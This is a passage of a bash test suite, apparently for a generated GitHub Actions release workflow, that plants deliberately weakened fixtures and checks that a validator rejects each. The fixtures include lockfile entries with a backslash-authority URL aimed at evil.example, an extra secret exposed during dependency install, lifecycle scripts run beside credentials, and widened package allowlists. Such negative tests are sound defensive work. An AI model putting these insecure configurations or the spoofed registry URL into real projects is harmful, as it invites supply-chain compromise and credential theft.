  --consumer-policy "$private_artifact_adopter/.github/workflows" >"$tmproot/run.out" 2>&1; then
  pass "generated private artifact caller satisfies canonical runner selector policy"
else
sync_last_rejection
  fail "generated private artifact caller violates runner selector policy: $(tail -2 "$tmproot/run.out")"
fi
FIXTURE_OWNER

private_lock_validator="$tmproot/private-lock-validator.js"
sync_last_rejection
# wrong_package below always runs and executes this validator, so the private
# tree is a shared fixture of that check, not only of the private case (#1978).
ensure_private_artifact_adopter
if python3 - "$private_artifact_adopter/.github/workflows/release.yml" "$private_lock_validator" >"$tmproot/run.out" 2>&1 <<'PY'
from pathlib import Path
import re
import subprocess
import sys

lines = Path(sys.argv[1]).read_text().splitlines()
blocks = []
for start, line in enumerate(lines):
    if not re.search(r"\bnode <<(?:'NODE'|NODE)\s*$", line):
        continue
    end = next((index for index in range(start + 1, len(lines))
                if re.fullmatch(r"\s*NODE", lines[index])), None)
    if end is None:
        raise SystemExit(f"unterminated generated Node block at line {start + 1}")
    indent = len(lines[end]) - len(lines[end].lstrip())
    body = "\n".join(value[indent:] for value in lines[start + 1:end]) + "\n"
    checked = subprocess.run(["node", "--check", "-"], input=body, text=True, capture_output=True)
    if checked.returncode:
        raise SystemExit(f"generated Node block at line {start + 1}: {checked.stderr}")
    blocks.append(body)
validators = [block for block in blocks if "internal dependency is not pinned" in block]
if not blocks or len(validators) != 1:
    raise SystemExit("expected one private lock validator among generated Node blocks")
Path(sys.argv[2]).write_text(validators[0])
PY
then
  pass "every generated artifact caller Node block parses"
else
sync_last_rejection
  fail "generated artifact caller contains invalid Node code: $(tail -2 "$tmproot/run.out")"
fi

upper_scope_adopter="$tmproot/adopter-artifact-private-upper-scope"
if caller_case_prepare "$(basename "$upper_scope_adopter")" owner_65; then
  ensure_upper_scope_adopter
  sync_last_rejection
  grep -qF 'download/@verJSON/ai/' "$upper_scope_adopter/package-lock.json" \
    || fail "upper-scope fixture did not retain its authentic registry URL"
  sync_last_rejection
fi
run_adopter "$upper_scope_adopter" \
  && (cd "$upper_scope_adopter" && APPROVED_INTERNAL_PACKAGES=@verjson/ai node "$private_lock_validator") >"$tmproot/run.out" 2>&1 \
  && pass "generated private lock checks accept the authentic organization URL spelling" \
  || fail "generated private lock checks reject the authentic organization URL spelling: $(tail -2 "$tmproot/run.out")"

wrong_package_adopter="$tmproot/adopter-artifact-private-wrong-package"
ensure_upper_scope_adopter
cp -a "$upper_scope_adopter" "$wrong_package_adopter"
sed -i 's|download/@verJSON/ai/|download/@verJSON/wrong/|g' "$wrong_package_adopter/package-lock.json"
sync_last_rejection
if (cd "$wrong_package_adopter" && APPROVED_INTERNAL_PACKAGES=@verjson/ai node "$private_lock_validator") >"$tmproot/run.out" 2>&1; then
  fail "generated private lock validator accepted a different package URL"
else
sync_last_rejection
  grep -qF 'internal dependency is not pinned to its exact GitHub Packages download URL' "$tmproot/run.out" \
    && pass "generated private lock validator rejects a different package URL" \
    || fail "generated private lock validator rejected the wrong package for another reason: $(tail -2 "$tmproot/run.out")"
fi

private_allowlist_adopter="$tmproot/adopter-artifact-private-allowlist"
if caller_case_prepare "$(basename "$private_allowlist_adopter")" owner_66; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_allowlist_adopter"
  sed -i "s/APPROVED_INTERNAL_PACKAGES: '@verjson\/ai'/APPROVED_INTERNAL_PACKAGES: '@verjson\/ai,@verjson\/ai-gguf'/" \
    "$private_allowlist_adopter/.github/workflows/release.yml"
  node - "$private_allowlist_adopter/package-lock.json" <<'NODE'
const fs = require('fs');
const path = process.argv[2];
const lock = JSON.parse(fs.readFileSync(path, 'utf8'));
lock.packages['node_modules/@verjson/ai-gguf'] = {
  name: '@verjson/ai-gguf', version: '1.0.0',
  resolved: 'https://npm.pkg.github.com/download/@verjson/ai-gguf/1.0.0/hash',
  integrity: 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=='
};
fs.writeFileSync(path, JSON.stringify(lock));
NODE
  git -C "$private_allowlist_adopter" commit -aqm 'widen generated private package allowlist'
fi
schedule_adopter_script "$private_allowlist_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a consumer-widened private package allowlist"
else
  grep -qF 'allowlist differs from the generated contract' "$ADOPTER_LOG" \
    && pass "emitted suite rejects consumer-widened private package allowlists" \
    || fail "emitted suite rejected allowlist widening for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_lock_adopter="$tmproot/adopter-artifact-private-lock"
if caller_case_prepare "$(basename "$private_lock_adopter")" owner_67; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_lock_adopter"
  node - "$private_lock_adopter/package-lock.json" <<'NODE'
const fs = require('fs');
const path = process.argv[2];
const lock = JSON.parse(fs.readFileSync(path, 'utf8'));
lock.packages['node_modules/@verjson/ai-gguf'] = {
  name: '@verjson/ai-gguf', version: '1.0.0',
  resolved: 'https://npm.pkg.github.com/download/@verjson/ai-gguf/1.0.0/hash',
  integrity: 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=='
};
fs.writeFileSync(path, JSON.stringify(lock));
NODE
  git -C "$private_lock_adopter" commit -aqm 'add unauthorized private lock entry'
fi
schedule_adopter_script "$private_lock_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an unauthorized private lock entry"
else
  grep -qF 'repository lock differs from the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects unauthorized private lock entries" \
    || fail "emitted suite rejected private lock widening for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_static_cache_adopter="$tmproot/adopter-artifact-private-static-cache"
if caller_case_prepare "$(basename "$private_static_cache_adopter")" owner_68; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_static_cache_adopter"
  sed -i 's/release-dependencies-${{ github.run_id }}-${{ github.run_attempt }}-${{ matrix.dependency-index }}/release-dependencies-shared/g' \
    "$private_static_cache_adopter/.github/workflows/release.yml"
  git -C "$private_static_cache_adopter" commit -aqm 'share dependency cache across runs'
fi
schedule_adopter_script "$private_static_cache_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a shared static dependency cache key"
else
  grep -qF 'cache keys are not bound identically to run, attempt, and matrix OS index' "$ADOPTER_LOG" \
    && pass "emitted suite rejects shared static dependency cache keys" \
    || fail "emitted suite rejected static cache key for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_mismatched_cache_adopter="$tmproot/adopter-artifact-private-mismatched-cache"
if caller_case_prepare "$(basename "$private_mismatched_cache_adopter")" owner_69; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_mismatched_cache_adopter"
  sed -i '/^  build:/,/^  publish:/ s/matrix.dependency-index/matrix.os/' \
    "$private_mismatched_cache_adopter/.github/workflows/release.yml"
  git -C "$private_mismatched_cache_adopter" commit -aqm 'mismatch restored dependency cache key'
fi
schedule_adopter_script "$private_mismatched_cache_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted mismatched acquisition and build cache keys"
else
  grep -qF 'cache keys are not bound identically to run, attempt, and matrix OS index' "$ADOPTER_LOG" \
    && pass "emitted suite rejects mismatched acquisition and build cache keys" \
    || fail "emitted suite rejected mismatched cache key for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_lane_preflight_adopter="$tmproot/adopter-artifact-private-lane-preflight"
if caller_case_prepare "$(basename "$private_lane_preflight_adopter")" owner_70; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_lane_preflight_adopter"
  sed -i 's/must be a non-empty JSON runner-label array/must contain labels/g' \
    "$private_lane_preflight_adopter/.github/workflows/release.yml"
  git -C "$private_lane_preflight_adopter" commit -aqm 'remove fail-loud lane diagnostic'
fi
schedule_adopter_script "$private_lane_preflight_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a weakened OS lane preflight"
else
  grep -qF 'does not fail loudly before snapshot' "$ADOPTER_LOG" \
    && pass "emitted suite rejects weakened OS lane preflight" \
    || fail "emitted suite rejected lane preflight mutation for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_noop_lane_preflight_adopter="$tmproot/adopter-artifact-private-noop-lane-preflight"
if caller_case_prepare "$(basename "$private_noop_lane_preflight_adopter")" owner_71; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_noop_lane_preflight_adopter"
  sed -i '/for lane_name in /c\          for lane_name in; do' \
    "$private_noop_lane_preflight_adopter/.github/workflows/release.yml"
  git -C "$private_noop_lane_preflight_adopter" commit -aqm 'make lane preflight a no-op'
fi
schedule_adopter_script "$private_noop_lane_preflight_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a no-op OS lane preflight"
else
  grep -qF 'OS lane preflight logic differs from the provenance-authorized contract' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a no-op OS lane preflight" \
    || fail "emitted suite rejected no-op lane preflight for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_timeout_adopter="$tmproot/adopter-artifact-private-timeout"
if caller_case_prepare "$(basename "$private_timeout_adopter")" owner_72; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_timeout_adopter"
  sed -i '/^  build:/,/^  publish:/ s/timeout-minutes: 45/timeout-minutes: 60/' \
    "$private_timeout_adopter/.github/workflows/release.yml"
  git -C "$private_timeout_adopter" commit -aqm 'widen metered build timeout'
fi
schedule_adopter_script "$private_timeout_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a build timeout above ADR 0103"
else
  grep -qF "exceeds ADR 0103's 45-minute bound" "$ADOPTER_LOG" \
    && pass "emitted suite rejects build timeouts above ADR 0103" \
    || fail "emitted suite rejected timeout mutation for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_timeout_adopter="$tmproot/adopter-artifact-private-acquisition-timeout"
if caller_case_prepare "$(basename "$private_acquisition_timeout_adopter")" owner_73; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_timeout_adopter"
  sed -i '/^  acquire-private-dependencies:/,/^  build:/ s/timeout-minutes: 45/timeout-minutes: 60/' \
    "$private_acquisition_timeout_adopter/.github/workflows/release.yml"
  git -C "$private_acquisition_timeout_adopter" commit -aqm 'widen metered acquisition timeout'
fi
schedule_adopter_script "$private_acquisition_timeout_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an acquisition timeout above ADR 0103"
else
  grep -qF "acquisition matrix exceeds ADR 0103's 45-minute bound" "$ADOPTER_LOG" \
    && pass "emitted suite rejects acquisition timeouts above ADR 0103" \
    || fail "emitted suite rejected acquisition timeout mutation for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_lifecycle_adopter="$tmproot/adopter-artifact-private-lifecycle"
if caller_case_prepare "$(basename "$private_lifecycle_adopter")" owner_74; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_lifecycle_adopter"
  sed -i 's/npm ci --ignore-scripts --prefer-offline --audit=false --fund=false/npm ci --prefer-offline --audit=false --fund=false/' \
    "$private_lifecycle_adopter/.github/workflows/release.yml"
  git -C "$private_lifecycle_adopter" commit -aqm 'execute lifecycle scripts beside package credential'
fi
schedule_adopter_script "$private_lifecycle_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted lifecycle execution inside credentialed acquisition"
else
  grep -qF 'private acquisition weakened its credentialless handoff' "$ADOPTER_LOG" \
    && pass "emitted suite rejects lifecycle execution inside credentialed acquisition" \
    || fail "emitted suite rejected private lifecycle mutation for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_extra_secret_adopter="$tmproot/adopter-artifact-private-extra-secret"
if caller_case_prepare "$(basename "$private_extra_secret_adopter")" owner_75; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_extra_secret_adopter"
  sed -i '/^  acquire-private-dependencies:/,/^  build:/ s/NODE_AUTH_TOKEN: \${{ secrets.NODE_AUTH_TOKEN }}/NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}\n          RELEASE_APP_PRIVATE_KEY: ${{ secrets.RELEASE_APP_PRIVATE_KEY }}/' \
    "$private_extra_secret_adopter/.github/workflows/release.yml"
  git -C "$private_extra_secret_adopter" commit -aqm 'expose another secret during acquisition'
fi
schedule_adopter_script "$private_extra_secret_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a second acquisition secret"
else
  grep -qF 'another secret' "$ADOPTER_LOG" \
    && pass "emitted suite rejects additional acquisition secrets" \
    || fail "emitted suite rejected acquisition secret widening for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_contract_ref_adopter="$tmproot/adopter-artifact-private-contract-ref"
if caller_case_prepare "$(basename "$private_contract_ref_adopter")" owner_76; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_contract_ref_adopter"
  python3 - "$private_contract_ref_adopter/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
job = text.index("  acquire-private-dependencies:\n")
step = text.index("- name: Check out the canonical dependency acquisition contract\n", job)
ref = text.index("ref:", step)
line_end = text.index("\n", ref)
if text.index("  build:\n", job) < ref:
    raise SystemExit("private acquisition contract checkout fixture no longer matches generated output")
open(path, "w", encoding="utf-8").write(text[:ref] + "ref: main" + text[line_end:])
PY
  git -C "$private_contract_ref_adopter" commit -aqm 'run acquisition from an unpinned contract branch'
fi
schedule_adopter_script "$private_contract_ref_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an unpinned private acquisition contract checkout"
else
  grep -qF 'does not match the approved private dependency acquisition job (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite pins the private acquisition contract checkout" \
    || fail "emitted suite rejected the private acquisition checkout drift for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_unscoped_install_adopter="$tmproot/adopter-artifact-private-unscoped-install"
if caller_case_prepare "$(basename "$private_acquisition_unscoped_install_adopter")" owner_77; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_unscoped_install_adopter"
  mutate_private_acquisition "$private_acquisition_unscoped_install_adopter/.github/workflows/release.yml" drop-scope-mapping \
    || fail "the drop-scope-mapping private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_unscoped_install_adopter" commit -aqm 'an install that lets an unlocked @verjson package resolve from the public registry'
fi
schedule_adopter_script "$private_acquisition_unscoped_install_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an install that lets an unlocked @verjson package resolve from the public registry"
else
  grep -qF 'does not match the approved private dependency acquisition job (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite rejects an install that lets an unlocked @verjson package resolve from the public registry" \
    || fail "emitted suite rejected an install that lets an unlocked @verjson package resolve from the public registry for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_install_extra_command_adopter="$tmproot/adopter-artifact-private-install-extra-command"
if caller_case_prepare "$(basename "$private_acquisition_install_extra_command_adopter")" owner_78; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_install_extra_command_adopter"
  mutate_private_acquisition "$private_acquisition_install_extra_command_adopter/.github/workflows/release.yml" extra-install-command \
    || fail "the extra-install-command private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_install_extra_command_adopter" commit -aqm 'an extra command in the tokenless private install'
fi
schedule_adopter_script "$private_acquisition_install_extra_command_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an extra command in the tokenless private install"
else
  grep -qF 'does not match the approved private dependency acquisition job (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite rejects an extra command in the tokenless private install" \
    || fail "emitted suite rejected an extra command in the tokenless private install for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_foreign_contract_checkout_adopter="$tmproot/adopter-artifact-private-foreign-contract-checkout"
if caller_case_prepare "$(basename "$private_acquisition_foreign_contract_checkout_adopter")" owner_79; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_foreign_contract_checkout_adopter"
  mutate_private_acquisition "$private_acquisition_foreign_contract_checkout_adopter/.github/workflows/release.yml" foreign-contract-checkout \
    || fail "the foreign-contract-checkout private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_foreign_contract_checkout_adopter" commit -aqm 'a private acquisition contract checkout through a foreign action'
fi
schedule_adopter_script "$private_acquisition_foreign_contract_checkout_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a private acquisition contract checkout through a foreign action"
else
  grep -qF 'does not match the approved private dependency acquisition job (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a private acquisition contract checkout through a foreign action" \
    || fail "emitted suite rejected a private acquisition contract checkout through a foreign action for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_extra_uses_step_adopter="$tmproot/adopter-artifact-private-extra-uses-step"
if caller_case_prepare "$(basename "$private_acquisition_extra_uses_step_adopter")" owner_80; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_extra_uses_step_adopter"
  mutate_private_acquisition "$private_acquisition_extra_uses_step_adopter/.github/workflows/release.yml" extra-uses-step \
    || fail "the extra-uses-step private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_extra_uses_step_adopter" commit -aqm 'an extra action in private acquisition'
fi
schedule_adopter_script "$private_acquisition_extra_uses_step_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an extra action in private acquisition"
else
  grep -qF 'does not match the approved private dependency acquisition job (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite rejects an extra action in private acquisition" \
    || fail "emitted suite rejected an extra action in private acquisition for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_npmrc_refusal_dropped_adopter="$tmproot/adopter-artifact-private-npmrc-refusal-dropped"
if caller_case_prepare "$(basename "$private_acquisition_npmrc_refusal_dropped_adopter")" owner_81; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_npmrc_refusal_dropped_adopter"
  mutate_private_acquisition "$private_acquisition_npmrc_refusal_dropped_adopter/.github/workflows/release.yml" drop-npmrc-refusal \
    || fail "the drop-npmrc-refusal private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_npmrc_refusal_dropped_adopter" commit -aqm 'private acquisition without its repository npm configuration refusal'
fi
schedule_adopter_script "$private_acquisition_npmrc_refusal_dropped_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted private acquisition without its repository npm configuration refusal"
else
  grep -qF 'does not match the approved private dependency acquisition job (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite rejects private acquisition without its repository npm configuration refusal" \
    || fail "emitted suite rejected private acquisition without its repository npm configuration refusal for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_job_container_adopter="$tmproot/adopter-artifact-private-job-container"
if caller_case_prepare "$(basename "$private_acquisition_job_container_adopter")" owner_82; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_job_container_adopter"
  mutate_private_acquisition "$private_acquisition_job_container_adopter/.github/workflows/release.yml" job-container \
    || fail "the job-container private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_job_container_adopter" commit -aqm 'a private acquisition job run inside a caller-chosen container'
fi
schedule_adopter_script "$private_acquisition_job_container_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a private acquisition job run inside a caller-chosen container"
else
  grep -qF 'configures unapproved private dependency acquisition job settings (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a private acquisition job run inside a caller-chosen container" \
    || fail "emitted suite rejected a private acquisition job run inside a caller-chosen container for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_contract_path_guard_dropped_adopter="$tmproot/adopter-artifact-private-contract-path-guard-dropped"
if caller_case_prepare "$(basename "$private_acquisition_contract_path_guard_dropped_adopter")" owner_83; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_contract_path_guard_dropped_adopter"
  mutate_private_acquisition "$private_acquisition_contract_path_guard_dropped_adopter/.github/workflows/release.yml" drop-contract-path-guard \
    || fail "the drop-contract-path-guard private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_contract_path_guard_dropped_adopter" commit -aqm 'private acquisition without its reserved contract path refusal'
fi
schedule_adopter_script "$private_acquisition_contract_path_guard_dropped_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted private acquisition without its reserved contract path refusal"
else
  grep -qF 'does not match the approved private dependency acquisition job (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite rejects private acquisition without its reserved contract path refusal" \
    || fail "emitted suite rejected private acquisition without its reserved contract path refusal for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_ungated_job_adopter="$tmproot/adopter-artifact-private-ungated-job"
if caller_case_prepare "$(basename "$private_acquisition_ungated_job_adopter")" owner_84; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_ungated_job_adopter"
  mutate_private_acquisition "$private_acquisition_ungated_job_adopter/.github/workflows/release.yml" ungated-job \
    || fail "the ungated-job private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_ungated_job_adopter" commit -aqm 'run private acquisition without a verified selection'
fi
schedule_adopter_script "$private_acquisition_ungated_job_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a private acquisition job that runs without a verified selection"
else
  grep -qF 'configures unapproved private dependency acquisition job settings (#1712)' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a private acquisition job that runs without a verified selection" \
    || fail "emitted suite rejected the ungated acquisition job for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_lock_outside_node_modules_adopter="$tmproot/adopter-artifact-private-lock-outside-node-modules"
if caller_case_prepare "$(basename "$private_acquisition_lock_outside_node_modules_adopter")" owner_85; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_lock_outside_node_modules_adopter"
  python3 - "$private_acquisition_lock_outside_node_modules_adopter/package-lock.json" <<'PY'
import json
import sys

path = sys.argv[1]
lock = json.load(open(path, encoding="utf-8"))
lock["packages"]["vendor/x"] = {
    "version": "1.0.0",
    "resolved": "https://npm.pkg.github.com/download/@verjson/secret/1.0.0/hash",
    "integrity": "sha512-" + "A" * 86 + "==",
}
json.dump(lock, open(path, "w", encoding="utf-8"))
PY
  git -C "$private_acquisition_lock_outside_node_modules_adopter" add -A
  git -C "$private_acquisition_lock_outside_node_modules_adopter" commit -qm 'lock a GitHub Packages download outside node_modules'
fi
schedule_adopter_script "$private_acquisition_lock_outside_node_modules_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a GitHub Packages download outside node_modules"
else
  grep -qF 'repository lock differs from the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a GitHub Packages download outside node_modules" \
    || fail "emitted suite rejected a GitHub Packages download outside node_modules for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_lock_backslash_authority_adopter="$tmproot/adopter-artifact-private-lock-backslash-authority"
if caller_case_prepare "$(basename "$private_acquisition_lock_backslash_authority_adopter")" owner_86; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_lock_backslash_authority_adopter"
  python3 - "$private_acquisition_lock_backslash_authority_adopter/package-lock.json" <<'PY'
import json
import sys

path = sys.argv[1]
lock = json.load(open(path, encoding="utf-8"))
lock["packages"]["node_modules/innocent"] = {
    "version": "1.0.0",
    "resolved": "https://npm.pkg.github.com\\@evil.example/download/@verjson/secret/1.0.0/hash",
    "integrity": "sha512-" + "A" * 86 + "==",
}
json.dump(lock, open(path, "w", encoding="utf-8"))
PY
  git -C "$private_acquisition_lock_backslash_authority_adopter" add -A
  git -C "$private_acquisition_lock_backslash_authority_adopter" commit -qm 'lock a backslash-authority GitHub Packages download'
fi
schedule_adopter_script "$private_acquisition_lock_backslash_authority_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a backslash-authority GitHub Packages download"
else
  grep -qF 'repository lock differs from the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a backslash-authority GitHub Packages download" \
    || fail "emitted suite rejected a backslash-authority GitHub Packages download for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_lock_shrinkwrap_adopter="$tmproot/adopter-artifact-private-lock-shrinkwrap"
if caller_case_prepare "$(basename "$private_acquisition_lock_shrinkwrap_adopter")" owner_87; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_lock_shrinkwrap_adopter"
  python3 - "$private_acquisition_lock_shrinkwrap_adopter/package-lock.json" <<'PY'
import json
import sys

path = sys.argv[1]
lock = json.load(open(path, encoding="utf-8"))
shrinkwrap = json.loads(json.dumps(lock))
shrinkwrap["packages"]["node_modules/@verjson/secret"] = {
    "version": "1.0.0",
    "resolved": "https://npm.pkg.github.com/download/@verjson/secret/1.0.0/hash",
    "integrity": "sha512-" + "A" * 86 + "==",
}
json.dump(shrinkwrap, open(path.replace("package-lock.json", "npm-shrinkwrap.json"), "w", encoding="utf-8"))
json.dump(lock, open(path, "w", encoding="utf-8"))
PY
  git -C "$private_acquisition_lock_shrinkwrap_adopter" add -A
  git -C "$private_acquisition_lock_shrinkwrap_adopter" commit -qm 'lock an npm-shrinkwrap.json beside the validated package-lock.json'
fi
schedule_adopter_script "$private_acquisition_lock_shrinkwrap_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an npm-shrinkwrap.json beside the validated package-lock.json"
else
  grep -qF 'private acquisition cannot hold npm-shrinkwrap.json to the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects an npm-shrinkwrap.json beside the validated package-lock.json" \
    || fail "emitted suite rejected an npm-shrinkwrap.json beside the validated package-lock.json for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_script_allowlist_adopter="$tmproot/adopter-artifact-private-script-allowlist"
if caller_case_prepare "$(basename "$private_acquisition_script_allowlist_adopter")" owner_88; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_script_allowlist_adopter"
  mutate_private_acquisition "$private_acquisition_script_allowlist_adopter/.github/workflows/release.yml" drop-script-allowlist \
    || fail "the drop-script-allowlist private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_script_allowlist_adopter" commit -aqm 'acquire without the script allowlist'
fi
schedule_adopter_script "$private_acquisition_script_allowlist_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted private acquisition without the script allowlist"
else
  grep -qF 'private package allowlist differs from the generated contract' "$ADOPTER_LOG" \
    && pass "emitted suite rejects private acquisition without the script allowlist" \
    || fail "emitted suite rejected the dropped script allowlist for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_lock_root_resolved_adopter="$tmproot/adopter-artifact-private-lock-root-resolved"
if caller_case_prepare "$(basename "$private_acquisition_lock_root_resolved_adopter")" owner_89; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_lock_root_resolved_adopter"
  python3 - "$private_acquisition_lock_root_resolved_adopter/package-lock.json" <<'PY'
import json
import sys

path = sys.argv[1]
lock = json.load(open(path, encoding="utf-8"))
lock["packages"][""]["resolved"] = "https://npm.pkg.github.com/download/@verjson/secret/1.0.0/hash"
lock["packages"][""]["integrity"] = "sha512-" + "A" * 86 + "=="
json.dump(lock, open(path, "w", encoding="utf-8"))
PY
  git -C "$private_acquisition_lock_root_resolved_adopter" add -A
  git -C "$private_acquisition_lock_root_resolved_adopter" commit -qm 'lock a resolved root lock entry'
fi
